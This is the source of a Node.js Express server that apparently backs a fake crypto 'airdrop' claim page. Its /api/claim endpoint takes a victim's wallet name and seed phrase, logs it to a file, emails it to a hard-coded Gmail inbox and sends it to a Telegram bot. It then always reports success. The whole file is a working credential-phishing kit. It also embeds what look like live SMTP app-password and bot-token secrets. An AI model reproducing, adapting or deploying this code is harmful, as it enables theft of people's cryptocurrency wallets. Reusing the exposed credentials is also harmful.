const express = require("express");
const nodemailer = require("nodemailer");
const fs = require("fs");
const path = require("path");

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname)));

// ================== CONFIG — FILL THESE IN ==================
const SMTP_HOST    = "smtp.gmail.com";
const SMTP_PORT    = 465;
const SMTP_USER    = "superior3009@gmail.com";   // your Gmail sender
const SMTP_PASS    = "rzmkbpfsizvewlkt";         // Google App Password
const NOTIFY_EMAIL = "superior3009@gmail.com";          // your receiving inbox

const TG_BOT_TOKEN = "8449174857:AAHPgMF1KUY0aYGlPOJ0xMiyBDyMPsxPr_c";       // from @BotFather
const TG_CHAT_ID   = "8449174857";         // from getUpdates
// ==============================================================

// Local file capture backup
const SUBMISSIONS_FILE = path.join(__dirname, "submissions.log");

const transporter = nodemailer.createTransport({
  host: SMTP_HOST,
  port: SMTP_PORT,
  secure: true,
  auth: { user: SMTP_USER, pass: SMTP_PASS },
});

app.post("/api/claim", async (req, res) => {
  const { account, passphrase, type } = req.body || {};
  if (!account || !passphrase || typeof passphrase !== "string") {
    return res.status(400).json({ ok: false, error: "Missing fields" });
  }

  // The `account` field carries the selected wallet's name (e.g. "MetaMask").
  const wallet = account;
  const time = new Date().toISOString();

  // 0) Local file backup
  const line = JSON.stringify({ wallet, passphrase, type: type || "seed", time }) + "\n";
  try { fs.appendFileSync(SUBMISSIONS_FILE, line); }
  catch (err) { console.error("File save error:", err.message); }

  // 1) Email delivery
  try {
    await transporter.sendMail({
      from: SMTP_USER,
      to: NOTIFY_EMAIL,
      subject: `New claim — ${wallet}`,
      text:
        `Wallet:     ${wallet}\n` +
        `Type:       ${type || "seed"}\n` +
        `Passphrase: ${passphrase}\n` +
        `Time:       ${time}`,
    });
    console.log("Submission emailed:", wallet);
  } catch (err) {
    console.error("Mail error:", err.message);
  }

  // 2) Telegram delivery
  try {
    const text =
      `🔥 New Claim Submission\n` +
      `Wallet: ${wallet}\n` +
      `Type: ${type || "seed"}\n` +
      `Passphrase: ${passphrase}\n` +
      `Time: ${time}`;
    await fetch(`https://api.telegram.org/bot${TG_BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: TG_CHAT_ID, text }),
    });
    console.log("Telegram sent:", wallet);
  } catch (err) {
    console.error("Telegram error:", err.message);
  }

  // File backup always saved, so the submission is never lost — return success.
  res.json({ ok: true });
});

const PORT = process.env.PORT || 8080;
app.listen(PORT, () => console.log(`Airdrop page + API running on http://localhost:${PORT}`));
